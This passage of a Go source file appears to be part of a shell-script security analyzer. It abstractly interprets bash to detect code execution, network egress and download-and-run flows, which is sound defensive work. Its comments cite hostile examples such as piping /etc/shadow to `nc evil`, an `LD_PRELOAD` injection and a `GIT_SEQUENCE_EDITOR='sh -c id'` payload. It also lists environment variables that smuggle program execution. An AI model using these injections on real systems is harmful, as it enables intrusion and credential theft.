package bash

import (
	"fmt"
	"path"
	"sort"
	"strconv"
	"strings"

	"mvdan.cc/sh/v3/expand"
	"mvdan.cc/sh/v3/syntax"

	"github.com/v0lka/flowsh/engine"
)

// ===========================================================================
// The abstract-execution layer
// ===========================================================================
//
// This file implements the transfer functions of the shell frontend: it walks
// the syntax tree with an abstract state Σ (see expand.go), expanding words,
// interpreting redirections, pipelines, control-flow and subshells, and folds
// the effects it discovers into a single aggregate.
//
// Two design points are worth stating up front.
//
//   - Effects of ordinary commands are obtained through the Resolver seam. The
//     binding layer (package bind) already knows how to turn a normalized
//     command invocation into effects, but it imports this package, so this
//     package cannot import it back. The seam inverts that dependency: the
//     caller injects the binder. Everything the shell itself contributes —
//     redirections, code-execution sinks, environment writes — is emitted here
//     directly.
//
//   - The analysis is bounded. Whenever it cannot finish (a loop whose
//     condition never becomes false, an undecidable branch taken to its limit)
//     it degrades to ⊤ rather than diverge, and it does so within a fixed
//     step budget so the wall-clock cost is bounded.

// Resolution is the outcome of resolving one command invocation through the
// Resolver seam: the effects the command contributes together with the
// derivations that justify each of them (the concrete flag/operand/source atoms
// the effect rests on). Threading both lets the composition layer build a
// why-trace that reaches all the way down to the knowledge base.
type Resolution struct {
	Effects     []engine.Effect
	Derivations []engine.Derivation
}

// Resolver is the seam through which the effect knowledge base is injected: it
// maps one normalized, fully-expanded command invocation to the effects it
// implies and to the derivations that justify them. Passing nil disables command
// binding — only the shell's own intrinsic effects are then reported.
type Resolver func(cmd *Command, prog *Program) Resolution

// ExecResult is the outcome of abstractly executing a shell program: the
// aggregate effect set, the final abstract state, the resolved invocations, and
// the ⊤ flags.
type ExecResult struct {
	Variant Variant `json:"variant"`
	File    string  `json:"file,omitempty"`
	Source  string  `json:"source"`

	// Top is true when the whole analysis degraded to ⊤ (a parse failure or an
	// exhausted budget); Reason explains why.
	Top    bool   `json:"top"`
	Reason string `json:"reason,omitempty"`

	// Conservative is true when the aggregate includes a ⊤ effect (CodeExec
	// over the any-target scope) even though the program as a whole was
	// analysed — e.g. because it feeds data to a code-execution sink.
	Conservative bool `json:"conservative"`

	Effects         []engine.Effect        `json:"effects"`
	Destructiveness engine.Destructiveness `json:"destructiveness"`

	// Derivations justifies every reported effect with the concrete source atoms
	// (flags, operands, redirections, sinks) it rests on, for the composition
	// layer's why-trace. It is analysis metadata, not part of the effect IR.
	Derivations []engine.Derivation `json:"-"`

	State *State     `json:"state,omitempty"`
	Cmds  []*Command `json:"cmds,omitempty"`
	Notes []string   `json:"notes,omitempty"`
}

// HasTop reports whether the aggregate effects include the ⊤ effect (CodeExec
// acting on the any-target scope).
func (r *ExecResult) HasTop() bool {
	if r == nil {
		return false
	}
	for _, e := range r.Effects {
		if isTopEffect(e) {
			return true
		}
	}
	return false
}

// ===========================================================================
// Bounds
// ===========================================================================

const (
	// defaultBudget bounds the number of interpreted steps: redirections,
	// statements, loop iterations and function calls all draw on it. When it is
	// exhausted the analysis yields ⊤, which is what makes "while true" cheap.
	defaultBudget = 50000
	// maxFuncDepth bounds function-call recursion.
	maxFuncDepth = 64
	// maxAliasDepth bounds alias-chain expansion.
	maxAliasDepth = 32
	// maxFindDepth bounds the nesting of `find … -exec find …` payloads, so a
	// self-similar action cannot recurse without bound.
	maxFindDepth = 8
	// maxRecorded bounds the resolved-invocation and note lists so that a
	// non-terminating loop cannot grow them without limit before the budget
	// stops it.
	maxRecorded = 1024
)

// Control-flow signals, propagated by execStmts until a loop or function
// consumes them.
const (
	ctlNone = iota
	ctlBreak
	ctlContinue
	ctlReturn
	ctlExit
)

// budgetError unwinds the interpreter when the step budget runs out.
type budgetError struct{ detail string }

// ===========================================================================
// Interpreter
// ===========================================================================

// interp is one abstract execution of a program.
type interp struct {
	src  string
	prog *Program
	norm *normalizer
	res  Resolver

	state  *State
	effs   []engine.Effect
	ders   []engine.Derivation
	cmds   []*Command
	notes  []string
	top    bool
	reason string

	// priorEffs and priorCmds hold the enclosing program's observed effects
	// and prior invocations when this interpreter analyses a composed child
	// program (ExecChild): the stateful conditions that read "an earlier
	// action of this program" — the module-shadowing rule of the sink gate's
	// package-manager exception — must see the parent's actions, not only the
	// child's own statements. They are analysis inputs only and never join
	// the child's effect fold, which the enclosing analysis already reports.
	priorEffs []engine.Effect
	priorCmds []*Command

	budget int
	depth  int
	// loopDepth counts the enclosing loops; a break/continue is only consumed
	// when it is > 0, so an unconsumed loop-control builtin is ignored (as bash
	// does) instead of silently abandoning the rest of the statement list.
	loopDepth int

	// scopeDepth counts the enclosing isolated scopes (subshells, pipeline
	// stages, background jobs, substitution bodies). Resolution state planted
	// inside one dies with it, so the leading-plant degradation (dx24/dx25)
	// applies only at depth 0.
	scopeDepth int
	// persistentCmdBase is the len(it.cmds) at which the current persistent
	// root scope started. It is 0 for the top-level program and set to the
	// child's starting command count by execChildShellProgram: the child shell's
	// opening state is a persistent root of its own, even when the parent ran
	// commands before invoking it.
	persistentCmdBase int

	// stdout/stdin fold the value flowing out of, and into, the command
	// currently being interpreted; they are what threads a pipeline. The
	// matching *Taint fields thread its provenance through the same channel.
	stdout      string
	stdoutKnown bool
	stdoutTaint engine.Taint
	stdin       string
	stdinKnown  bool
	stdinTaint  engine.Taint
	// stdinNet records that the value flowing into the current command came,
	// this pipeline, from a network egress (a NetEgress stage upstream). It is
	// the flow evidence for a download cradle: a code-execution sink fed by
	// network content. It is threaded alongside stdin/stdinTaint.
	stdinNet bool

	// status/statusKnown record the exit status of the last command, when the
	// analysis can pin it down; they decide && / || / if / while branches.
	status      int
	statusKnown bool

	// ctl is the pending control-flow signal.
	ctl int

	// subst records the stdout (and its knownness) captured for every command
	// and process substitution node encountered during expansion.
	subst map[syntax.Node]substInfo

	// substDone records the substitution nodes already executed for the
	// statement currently being interpreted, so a word's pre-scan and the
	// expander's own hook run each substitution exactly once (Findings 37/74).
	substDone map[syntax.Node]bool

	// stdinFed records that the statement's standard input is fed real data — a
	// heredoc, a here-string, a redirection from a file or the previous pipeline
	// stage — as opposed to being empty or closed. A program that reads a
	// command language from its input is only a code sink when it is fed
	// (Finding 60).
	stdinFed bool

	// pendingEgress records the effect indexes of the socket redirections this
	// statement emitted (/dev/tcp, /dev/udp). Their payload is the command's
	// output, whose provenance is only known after the command has been bound,
	// so the taint is joined onto them at the end of the statement (Finding 23).
	pendingEgress []int

	// socketFD maps a file descriptor to the socket endpoint a `exec 3<>/dev/tcp/…`
	// redirection bound it to, so a later `>&3` is reported as the egress it
	// really is (Finding 23).
	socketFD map[string]string

	// fdFile maps a file descriptor to the file an `exec N<FILE` redirection
	// bound it to, so a later read of /dev/fd/N, /proc/self/fd/N or
	// /dev/stdin resolves to that file and its secret label (Finding 94).
	fdFile map[string]string
	// fdDest records, per descriptor, the write destination a bare `exec
	// N>DEST` bound it to for the rest of the program: the effect index of
	// the destination and its path (a file) — a socket destination is a
	// NetEgress effect. Every later statement's output provenance is joined
	// onto it, since the commands inherit the descriptor (Finding 79).
	fdDest map[string]fdDestination
	// persistFD is set while the redirections of a bare `exec` statement are
	// walked: those are the redirections that outlive the statement.
	persistFD bool
	// coprocs maps a coprocess name (COPROC when unnamed) to the NetEgress
	// effect indexes its body emitted: a later write into its stdin pipe
	// (`>&${NAME[1]}`) is what the body sends, so the write's provenance is
	// joined onto those effects (Finding 95).
	coprocs map[string][]int
	// payloadDepth bounds the nesting of command-operand programs.
	payloadDepth int
	// detached is set while a background/coprocess statement is executing: the
	// job outlives the analysed command's lifecycle, so a shell program it
	// launches (a `-c` payload or a statically-known stdin body) is not walked
	// as part of the command's own bounded execution — the code-execution
	// sink keeps its ⊤ instead. The statement's own concrete effects (a plain
	// `sleep 5 &`, a redirection, a resolved command) are still reported
	// normally; only the child-shell-program recursion stands down.
	detached bool

	// stmtRedirs accumulates the resolved redirections of the statement
	// currently executing; cmdRedirs is the snapshot taken once the statement's
	// own redirections are done, which the command dispatched by that statement
	// carries on Command.Redirs. Both are saved/restored around each statement
	// so nested statements (a command substitution expanding its own redirects)
	// can never leak into an enclosing command's view.
	stmtRedirs []ExecRedirect
	cmdRedirs  []ExecRedirect

	// substMemo/procMemo memoise the substitution side effects already performed
	// within the statement currently being interpreted, so that a word whose
	// substitutions are expanded twice — a `[[ … ]]` clause is walked once by
	// expandSubstsIn and again by testFileReads — runs each substitution only
	// once. They are non-nil only while such a clause is being executed.
	substMemo map[*syntax.CmdSubst]substInfo
	procMemo  map[*syntax.ProcSubst]bool

	// funcRaw holds the raw bodies of the program's functions, so the
	// interpreter can execute them.
	funcRaw map[string]*syntax.FuncDecl

	// hashTable is the shell's command-hash table: the name → path bindings
	// `hash -p PATH NAME` installs. bash resolves a hashed name before it
	// searches PATH, so a hashed invocation runs the recorded binary and not
	// the knowledge-base row of the name (Finding 76). An entry whose path is
	// empty is a binding the analysis cannot resolve: the named invocation must
	// then degrade to ⊤ rather than bind the name's own row.
	hashTable map[string]string
	// hashOpaque records a `hash -p` whose NAME operand is not statically
	// known: any name may then have been rebound, so name resolution itself is
	// no longer bounded.
	hashOpaque bool
	// hashOpaqueWhy names the construct that made name resolution unprovable,
	// so the ⊤ effect's reason names the real cause (a `hash -p`, a `PATH`
	// assignment, a write to `BASH_CMDS`).
	hashOpaqueWhy string
	// localVars is the stack of active lexical local-name sets (one frame per
	// function call or isolated scope). Local declarations take effect in
	// execution order: a `local`/`declare`/`typeset` executed in a function adds
	// its names to the innermost frame, and localSaved holds the caller bindings
	// snapshotted when each name first became local.
	localVars []map[string]bool
	// localSaved is aligned with localVars: the bindings shadowed by the local
	// declarations executed in that frame, restored when the frame ends.
	localSaved [][]savedVar
	// nonLocalResMutations counts resolution-state mutations that survive the
	// enclosing function call. callFunc saves the resolution state on entry and
	// restores it on return only while this count is unchanged: a persistent
	// mutation (a plain `PATH=` or a `hash -p`) keeps the state it produced,
	// while a `local PATH=` does not leak out.
	nonLocalResMutations int
	// nonLocalOpaque counts opaque-resolution markers set by persistent (not
	// function-local) mutations. callFunc uses it to undo a local-only opacity
	// marker while keeping the persistent hash-table entries of the same call.
	nonLocalOpaque int
	// aliasOpaque records an `alias`/`unalias` whose operand is not statically
	// known: the alias table may then differ from the analysed one in a way the
	// analysis cannot reconstruct, so an alias-body expansion is not bounded.
	aliasOpaque bool
	// staged is the set of path keys (engine.PathKey) an earlier command wrote
	// with credential material, so a later read of one is a secret source and
	// the upload that follows pairs with it (Finding 94). It persists across
	// statements, in execution order, and is never narrowed.
	staged map[string]bool
	// findDepth bounds the nesting of find(1) exec payloads.
	findDepth int
	// payloadOrigin is the position of the outermost command that launched the
	// nested shell program being walked (zero at top level); commands added
	// during that walk carry it as Command.Origin.
	payloadOrigin Pos
	// failureBranch is true while abstract execution walks the right-hand
	// side of a `||`; each command created there records it.
	failureBranch bool
}

// newInterpVars builds an interpreter whose abstract state is additionally
// seeded with vars: name→value bindings the embedding host knows from its own
// context (a session temp directory, a workspace path, …) that the script text
// alone does not determine. Each binding becomes a set, statically-known
// variable, so later $name reads resolve exactly like a literal in-script
// assignment would have made them. Seeding never weakens a variable the shell
// model already knows: an empty name and a readonly collision (the seeded
// status parameters) are skipped. A nil/empty table reproduces the plain
// interpreter state.
func newInterpVars(src string, prog *Program, r Resolver, f *syntax.File, vars map[string]string) *interp {
	it := &interp{
		src:       src,
		prog:      prog,
		norm:      newNormalizer(src),
		res:       r,
		state:     NewState(),
		budget:    defaultBudget,
		subst:     map[syntax.Node]substInfo{},
		funcRaw:   collectFuncsRaw(f),
		hashTable: map[string]string{},
		staged:    map[string]bool{},
	}
	for name, value := range vars {
		if name == "" {
			continue
		}
		if v := it.state.Get(name); v != nil && v.Readonly {
			continue
		}
		it.state.SetKnown(name, value, engine.TaintBottom())
	}
	// Aliases and functions are intentionally NOT preloaded: bash applies an
	// alias only from the point it is declared, and a function definition only
	// when the definition statement executes. Preloading them would let a later
	// (or never-executed) declaration rewrite an earlier use — a dead
	// `if false; then curl() { :; }; fi` would shadow the real curl (Finding 4).
	// `execFuncDecl` installs each function into the executable table as its
	// definition runs, and the `alias` builtin installs aliases as it executes.
	if prog != nil && prog.Variant == POSIX {
		// POSIX sh has no shopt: aliases are expanded by default there, while
		// bash requires `shopt -s expand_aliases` in a non-interactive shell.
		it.state.ExpandAliases = true
	}
	return it
}

// collectFuncsRaw indexes every function definition in the raw syntax tree.
func collectFuncsRaw(f *syntax.File) map[string]*syntax.FuncDecl {
	out := map[string]*syntax.FuncDecl{}
	if f == nil {
		return out
	}
	syntax.Walk(f, func(n syntax.Node) bool {
		if fd, ok := n.(*syntax.FuncDecl); ok && fd.Name != nil {
			out[fd.Name.Value] = fd
		}
		return true
	})
	return out
}

// step charges one unit against the budget and unwinds with budgetError when it
// is exhausted.
func (it *interp) step() {
	it.budget--
	if it.budget <= 0 {
		panic(budgetError{"step budget exhausted"})
	}
}

// resolutionProgram returns the program handed to the resolver, restricted to
// the aliases declared so far. bash applies an alias only from the point it is
// declared, so a declaration that runs after a use (or never runs) must not
// rewrite that use; the interpreter installs aliases as the `alias` builtin
// executes, and this view keeps the binder's own alias resolution in step.
func (it *interp) resolutionProgram() *Program {
	if it.prog == nil {
		return it.prog
	}
	p := *it.prog
	p.Aliases = make(map[string]*Alias, len(it.state.Aliases))
	// bash expands aliases in a non-interactive shell only under
	// `shopt -s expand_aliases` (POSIX sh always does), so the binder's alias
	// table is populated only when the option is on; otherwise `alias cat=echo`
	// would still rewrite the following `cat` (Finding 35).
	if it.state.ExpandAliases {
		for n, v := range it.state.Aliases {
			p.Aliases[n] = &Alias{Name: n, Value: v}
		}
	}
	// Functions, like aliases, resolve only from the point their definition
	// executed (Finding 4): the binder's function-shadow test must consult the
	// executable table, not every body in the file.
	p.Funcs = make(map[string]*Func, len(it.state.Funcs))
	for n, v := range it.state.Funcs {
		p.Funcs[n] = v
	}
	return &p
}

// resolutionProgramExcluding returns the resolver's view of the program with
// the named alias suppressed. bash expands an alias only for an UNQUOTED
// command word, so a quoted or backslash-escaped name must resolve as the real
// command even when the alias table holds a body for it (Finding 78).
func (it *interp) resolutionProgramExcluding(name string) *Program {
	p := it.resolutionProgram()
	if p == nil {
		return nil
	}
	if _, ok := p.Aliases[name]; !ok {
		return p
	}
	cp := *p
	cp.Aliases = make(map[string]*Alias, len(p.Aliases))
	for n, a := range p.Aliases {
		if n == name {
			continue
		}
		cp.Aliases[n] = a
	}
	return &cp
}

// ===========================================================================
// Entry point
// ===========================================================================

// Exec parses src as variant v and abstractly executes it, returning the
// aggregate effect set and the final state. r is the effect resolver (nil means
// no command binding). Exec never panics: a parse failure, an internal error, or
// an exhausted budget all degrade to a ⊤ result.
func Exec(v Variant, name, src string, r Resolver) (res *ExecResult) {
	return execChild(v, name, src, r, nil, nil, nil)
}

// ExecWithVars is Exec with an optional host-supplied set of variable bindings
// seeded into the initial abstract state (nil/empty reproduces Exec).
func ExecWithVars(v Variant, name, src string, r Resolver, vars map[string]string) (res *ExecResult) {
	return execChild(v, name, src, r, vars, nil, nil)
}

// ExecChild is ExecWithVars for a composed child shell program: the child is
// analysed as its own program (its own statements, effect fold and state),
// while the stateful conditions that read "an earlier action of this program"
// — the sink gate's module-shadowing rule, and the archive extraction it
// includes — also see the enclosing program's observed effects and prior
// invocations. The JavaScript Bun.$ facade uses it so
// `Bun.write(Bun.file("pip.py"), …); Bun.$\`python -m pip install …\“
// degrades exactly like the Bun.spawn and bash spellings of the same program:
// the composed child runs in the same working directory after the enclosing
// program's writes, so CPython's -m resolution sees them. The prior facts are
// analysis inputs only — they do not join the child's effect fold, which the
// enclosing analysis already reports.
func ExecChild(v Variant, name, src string, r Resolver, vars map[string]string, priorEffs []engine.Effect, priorCmds []*Command) (res *ExecResult) {
	return execChild(v, name, src, r, vars, priorEffs, priorCmds)
}

// execChild is the shared entry: Exec and ExecWithVars pass no prior facts.
func execChild(v Variant, name, src string, r Resolver, vars map[string]string, priorEffs []engine.Effect, priorCmds []*Command) (res *ExecResult) {
	var it *interp
	defer func() {
		if rec := recover(); rec != nil {
			if it != nil {
				res = it.finish(rec)
				return
			}
			res = topResult(v, name, src, fmt.Sprintf("internal failure: %v", rec))
		}
	}()

	lang, ok := v.langVariant()
	if !ok {
		return topResult(v, name, src, "unknown shell variant "+strconv.Quote(string(v)))
	}
	if nestingTooDeep(src) {
		return topResult(v, name, src, "input nesting too deep")
	}
	parser := syntax.NewParser(syntax.Variant(lang))
	f, err := parser.Parse(strings.NewReader(src), name)
	if err != nil {
		return topResult(v, name, src, err.Error())
	}
	syntax.Simplify(f)

	prog := &Program{Variant: v, File: name, Source: src, Stmts: []*Stmt{}}
	newNormalizer(src).fill(f, prog)

	it = newInterpVars(src, prog, r, f, vars)
	it.priorEffs, it.priorCmds = priorEffs, priorCmds
	it.execStmts(f.Stmts)
	return it.result()
}

// ExecBash is Exec for the bash dialect.
func ExecBash(src string, r Resolver) *ExecResult { return Exec(Bash, "script", src, r) }

// topResult builds a fully-⊤ result.
func topResult(v Variant, name, src, reason string) *ExecResult {
	rep := engine.NewReport()
	rep.Effects = []engine.Effect{topEffect(engine.ModeDirect)}
	rep.Normalize()
	return &ExecResult{
		Variant:         v,
		File:            name,
		Source:          src,
		Top:             true,
		Reason:          reason,
		Conservative:    true,
		Effects:         rep.Effects,
		Destructiveness: rep.Destructiveness,
		State:           NewState(),
		Notes:           []string{reason},
	}
}

// finish turns a recovered panic into a ⊤ result, preserving whatever effects
// were discovered before the unwinding.
func (it *interp) finish(rec interface{}) *ExecResult {
	if b, ok := rec.(budgetError); ok {
		it.markTop("analysis budget exhausted: " + b.detail)
	} else {
		it.markTop(fmt.Sprintf("internal failure: %v", rec))
	}
	return it.result()
}

// result folds the accumulated effects into their canonical form.
func (it *interp) result() *ExecResult {
	rep := engine.NewReport()
	rep.Effects = it.effs
	rep.Normalize()

	cons := it.top
	for _, e := range rep.Effects {
		if isTopEffect(e) {
			cons = true
		}
	}
	// The JSON contract requires `reason` whenever `conservative` or `top` is
	// set: a result made conservative by an ordinary ⊤ effect (rather than by
	// markTop) still needs an explanation.
	reason := it.reason
	if cons && reason == "" {
		reason = "analysis includes an unbounded (⊤) effect"
	}
	return &ExecResult{
		Variant:         it.prog.Variant,
		File:            it.prog.File,
		Source:          it.prog.Source,
		Top:             it.top,
		Reason:          reason,
		Conservative:    cons,
		Effects:         rep.Effects,
		Destructiveness: rep.Destructiveness,
		Derivations:     it.ders,
		State:           it.state,
		Cmds:            it.cmds,
		Notes:           dedupStrings(it.notes),
	}
}

// markTop flags the whole analysis as ⊤ and records a ⊤ effect.
func (it *interp) markTop(reason string) {
	if !it.top {
		it.top, it.reason = true, reason
	}
	it.addNote(reason)
	it.effs = append(it.effs, topEffect(engine.ModeDirect))
}

// markTopEffect records a ⊤ effect for one sub-computation (a sink) without
// claiming the whole program is unanalysable. It returns the effect so the
// caller can attach a derivation citing the construct that produced it.
func (it *interp) markTopEffect(reason string) engine.Effect {
	return it.markTopEffectFlow(reason, engine.FlowNone)
}

// markTopConditionalEffect records a ⊤ CodeExec in the conditional mode: the
// payload runs only when the invocation's condition holds (a matched file, an
// alias invocation). The conditional mode keeps the effect from merging with
// the binder's targeted DIRECT CodeExec for the same payload, so both the
// targeted effect and the escalation survive the report fold (dx17).
func (it *interp) markTopConditionalEffect(reason string) engine.Effect {
	it.addNote(reason)
	e := topEffect(engine.ModeConditional)
	it.effs = append(it.effs, e)
	return e
}

// markTopEffectFlow is markTopEffect with an explicit network-flow role: a ⊤
// code execution that is the sink of a network data flow (FlowCradle) is
// recorded as such, so the report can assert the download-cradle flow rather
// than leave it to be inferred from co-occurrence.
func (it *interp) markTopEffectFlow(reason string, flow engine.FlowRole) engine.Effect {
	it.addNote(reason)
	e := topEffect(engine.ModeDirect)
	e.NetFlow = flow
	it.effs = append(it.effs, e)
	return e
}

// taintIsNetwork reports whether a value's provenance marks it as content that
// arrived over the network: it carries the network label, or its provenance is
// unknown (⊤), which conservatively includes network content.
//
// "Untrusted" is deliberately not network content. Every command substitution
// is untrusted — it is the output of code the analysis did not itself run —
// whether it fetched a URL or read a local file, so treating untrusted as
// network content asserted a download cradle for `sh -c "$(cat local.txt)"`
// (see code review #4). The network label is attached where the analysis
// actually established the flow: the pipeline's value flow (stdinNet) and a
// substitution whose body performed a network effect (substInfo.net).
func taintIsNetwork(t engine.Taint) bool {
	return t.IsTop() || t.Contains(engine.TaintNetwork)
}

// sinkFlowRole returns the network-flow role of a code-execution sink fed by
// the current value flow: FlowCradle when the sink consumes network content
// (the pipeline's upstream stages contain a network egress, or the value
// flowing in — via standard input or a command-substitution argument — carries
// the network provenance label), and FlowNone otherwise. A sink fed only
// untrusted-but-local data (a local file read, stdin) is not a cradle.
func (it *interp) sinkFlowRole(cmd *Command) engine.FlowRole {
	if it.stdinNet || taintIsNetwork(it.stdinTaint) {
		return engine.FlowCradle
	}
	if cmd != nil {
		for _, a := range cmd.Args {
			if a != nil && taintIsNetwork(a.Taint) {
				return engine.FlowCradle
			}
		}
	}
	return engine.FlowNone
}

// ===========================================================================
// Effects
// ===========================================================================

func topEffect(mode engine.EffectMode) engine.Effect {
	return engine.Effect{
		Kind:       engine.KindCodeExec,
		Target:     engine.ScopeTop(),
		Mode:       mode,
		Certainty:  engine.CertaintyCertain,
		Taint:      engine.TaintBottom(),
		Reversible: false,
	}
}

func isTopEffect(e engine.Effect) bool {
	return e.Kind == engine.KindCodeExec && e.Target.IsTop()
}

// execEnvVars are the environment variables whose *value* the runtime executes
// (Finding 45). The list covers the documented option channels of interpreters
// and loaders, the helper-program channels of the network clients, and the
// shell's own startup hook: `JAVA_TOOL_OPTIONS=-agentlib:jdwp=…`,
// `LD_PRELOAD=/tmp/x.so`, `SSH_ASKPASS=/tmp/evil`, `RSYNC_RSH=/tmp/evil`,
// `GIT_SSH_COMMAND=…`, `BASH_ENV=/tmp/x.sh` each run a program (or open an
// unauthenticated debug listener) although the assignment itself looks inert.
var execEnvVars = map[string]bool{
	"JAVA_TOOL_OPTIONS": true,
	"_JAVA_OPTIONS":     true,
	"JDK_JAVA_OPTIONS":  true,
	"LD_PRELOAD":        true,
	"LD_AUDIT":          true,
	"SSH_ASKPASS":       true,
	"RSYNC_RSH":         true,
	"GIT_SSH_COMMAND":   true,
	"GIT_SSH":           true,
	"GIT_EXTERNAL_DIFF": true,
	"GIT_PAGER":         true,
	"GIT_EDITOR":        true,
	"PAGER":             true,
	"MANPAGER":          true,
	"EDITOR":            true,
	"VISUAL":            true,
	"BASH_ENV":          true,
	"ENV":               true,
	"PERL5OPT":          true,
	"RUBYOPT":           true,
	"NODE_OPTIONS":      true,
	"LESSOPEN":          true,
	"PROMPT_COMMAND":    true,
	// The remaining documented helper-program channels (the environment-channel extension, wave
	// 58): each names a program the tool runs at a point the command line does
	// not show. `GIT_SEQUENCE_EDITOR='sh -c id' git rebase -i`,
	// `GIT_ASKPASS=/tmp/e git fetch`, `SUDO_ASKPASS=/tmp/e sudo -A id`,
	// `SYSTEMD_EDITOR=/tmp/e systemctl edit u` and
	// `KUBECTL_EXTERNAL_DIFF=/tmp/e kubectl diff` all executed a program while
	// the report stayed a bounded EnvWrite, so a code-execution-denying policy
	// allowed them.
	"GIT_SEQUENCE_EDITOR":   true,
	"GIT_ASKPASS":           true,
	"GIT_PROXY_COMMAND":     true,
	"SUDO_ASKPASS":          true,
	"SYSTEMD_EDITOR":        true,
	"KUBECTL_EXTERNAL_DIFF": true,
	// GIT_CONFIG_COUNT/KEY_n/VALUE_n (and the older GIT_CONFIG_PARAMETERS)
	// carry git configuration through the environment, exactly as `git -c
	// key=value` does. The key is a separate variable's value, so which setting
	// it names cannot be resolved statically — and an exec-bearing setting
	// (core.pager, core.editor, core.sshCommand, core.askPass, diff.external)
	// would run a program. The whole channel is therefore a code-execution sink.
	"GIT_CONFIG_PARAMETERS": true,
	// Loader and template channels (Finding 16): DYLD_INSERT_LIBRARIES and
	// LD_LIBRARY_PATH make the dynamic loader open an attacker-supplied
	// library, and GIT_TEMPLATE_DIR seeds a new repository with hooks that the
	// next commit executes. None names a program on the command line, so each
	// was reported as a bounded EnvWrite while code ran.
	"DYLD_INSERT_LIBRARIES": true,
	"DYLD_LIBRARY_PATH":     true,
	"LD_LIBRARY_PATH":       true,
	"GIT_TEMPLATE_DIR":      true,
	// Program-lookup and configuration channels of git (Findings 46/69/70):
	// GIT_EXEC_PATH names the directory git searches for its own helpers
	// (`git-remote-https`, `git-<subcommand>`), so a program under the
	// attacker's directory runs in place of the transport; GIT_DIR and
	// GIT_COMMON_DIR relocate the repository, whose $GIT_DIR/hooks the
	// hook-bearing subcommands execute; XDG_CONFIG_HOME relocates the second
	// user configuration file ($XDG_CONFIG_HOME/git/config), whose
	// core.hooksPath/core.pager/alias.* keys run programs. A directory or a
	// configuration file names no single program, so the executed subject is
	// left unresolved (⊤); GIT_DIR/GIT_COMMON_DIR keep the directory as the
	// target, exactly as `core.hooksPath=DIR` does.
	"GIT_EXEC_PATH":   true,
	"GIT_DIR":         true,
	"GIT_COMMON_DIR":  true,
	"XDG_CONFIG_HOME": true,
	// Editor channels of the privilege and version-control clients (Findings
	// 71/72/75): sudoedit runs SUDO_EDITOR before VISUAL/EDITOR (man sudo),
	// hg runs HGEDITOR/HGMERGE, svn runs SVN_EDITOR, cvs runs CVS_EDITOR, and
	// bash's `fc` runs FCEDIT (zsh: HISTEDITOR). Each executed a program while
	// the report stayed a bounded EnvWrite.
	"SUDO_EDITOR": true,
	"SVN_EDITOR":  true,
	"HGEDITOR":    true,
	"HGMERGE":     true,
	"CVS_EDITOR":  true,
	"FCEDIT":      true,
	"HISTEDITOR":  true,
}

// execEnvOpaqueVars are the exec-environment channels whose value is a
// directory or a configuration location rather than a program: the runtime
// executes whatever program sits under it, which the value does not name, so
// the effect is ⊤ even for a statically known value (Findings 46/70).
var execEnvOpaqueVars = map[string]bool{
	"GIT_EXEC_PATH":   true,
	"XDG_CONFIG_HOME": true,
}

// gitConfigEnvPrefix is the family GIT_CONFIG_COUNT/GIT_CONFIG_KEY_<n>/
// GIT_CONFIG_VALUE_<n>: git's environment configuration channel (the environment-channel extension).
const gitConfigEnvPrefix = "GIT_CONFIG_"

// optionChannelEnvVars are environment variables whose value is not a program
// but a list of *options* the tool applies to its own invocation. A value the
// analysis cannot resolve may name an exec-bearing option, and a resolvable one
// is inspected for exactly those options (the environment-channel extension).
var optionChannelEnvVars = map[string]bool{
	"TAR_OPTIONS": true,
}

// tarExecOptions are the tar options that run a program, in the spellings
// `TAR_OPTIONS` accepts. They are the env twin of the option-level declarations
// Findings 32/44/80 pin (`--rsh-command`, `--to-command`, `-I`, `-F`).
var tarExecOptions = []string{
	"--to-command", "--rsh-command", "--use-compress-program",
	"--info-script", "--new-volume-script", "--checkpoint-action=exec",
	"-I", "-F",
}

// execOptionChannel reports whether an assignment to an option-channel variable
// makes the runtime execute a program: an unresolved value may name an exec
// option, and a resolved one is searched for the documented exec options.
func execOptionChannel(name, val string, known bool) bool {
	if !optionChannelEnvVars[name] {
		return false
	}
	if !known {
		return true
	}
	for _, opt := range tarExecOptions {
		if strings.Contains(val, opt) {
			return true
		}
	}
	return false
}

// ExecEnvVar reports whether an assignment to name reaches the
// code-execution channel: a program-valued variable, an option channel, or
// git's environment configuration family. It is the single source of truth
// shared by the shell's own assignment channels (a prefix assignment, an `env`
// operand, an `export`) and the binder's copy of them, through ExecEnvEffect.
func ExecEnvVar(name string) bool {
	return execEnvVars[name] || optionChannelEnvVars[name] ||
		strings.HasPrefix(name, gitConfigEnvPrefix)
}

// ExecEnvEffect builds the code-execution effect an assignment to an
// exec-bearing variable implies. The assigned program is named when the value
// is a statically known path; an option string (`-agentlib:…`) or a dynamic
// value leaves the subject unresolved (⊤). Clearing the variable (`VAR=`) runs
// nothing. It is the exported entry point of the channel ExecEnvVar denotes, so
// a caller that holds a normalized assignment — the binder's copy of the shell's
// assignment channels — lowers it with the same rules instead of re-deriving
// them.
// execEnvValueIsCommandLine reports whether an exec-environment value spells a
// command line rather than a single program: whitespace or a shell operator
// means the runtime splits or interprets it, so its effects cannot be bounded
// by the program name alone (Finding 33).
func execEnvValueIsCommandLine(val string) bool {
	return strings.ContainsAny(val, " \t\n|;&$`<>")
}

func ExecEnvEffect(name, val string, known bool, taint engine.Taint) (engine.Effect, bool) {
	if !ExecEnvVar(name) {
		return engine.Effect{}, false
	}
	if known && val == "" {
		// Clearing either channel runs nothing.
		return engine.Effect{}, false
	}
	// An option channel and git's environment configuration name no program of
	// their own: the executed subject is whatever the option or the setting
	// names, which the command line (and therefore the analysis) does not show.
	// An unresolved option channel is treated the same way, because the value it
	// holds cannot be inspected.
	if optionChannelEnvVars[name] {
		if !execOptionChannel(name, val, known) {
			return engine.Effect{}, false
		}
		return engine.Effect{
			Kind:       engine.KindCodeExec,
			Target:     engine.ScopeTop(),
			Mode:       engine.ModeDirect,
			Certainty:  engine.CertaintyCertain,
			Taint:      taint,
			Reversible: false,
		}, true
	}
	if strings.HasPrefix(name, gitConfigEnvPrefix) {
		return engine.Effect{
			Kind:       engine.KindCodeExec,
			Target:     engine.ScopeTop(),
			Mode:       engine.ModeDirect,
			Certainty:  engine.CertaintyCertain,
			Taint:      taint,
			Reversible: false,
		}, true
	}
	target := engine.ScopeTop()
	if known && val != "" && !strings.HasPrefix(val, "-") && !execEnvValueIsCommandLine(val) && !execEnvOpaqueVars[name] {
		// The value names the program (a path or a bare command name). An
		// option string (-agentlib:…) names no subject of its own, and a value
		// that spells a whole command line (`EDITOR='cat /etc/shadow | nc evil
		// 1'`) is interpreted by the runtime rather than exec'd as one program,
		// so it stays ⊤ (Finding 33).
		target = engine.ScopeOf(val)
	}
	return engine.Effect{
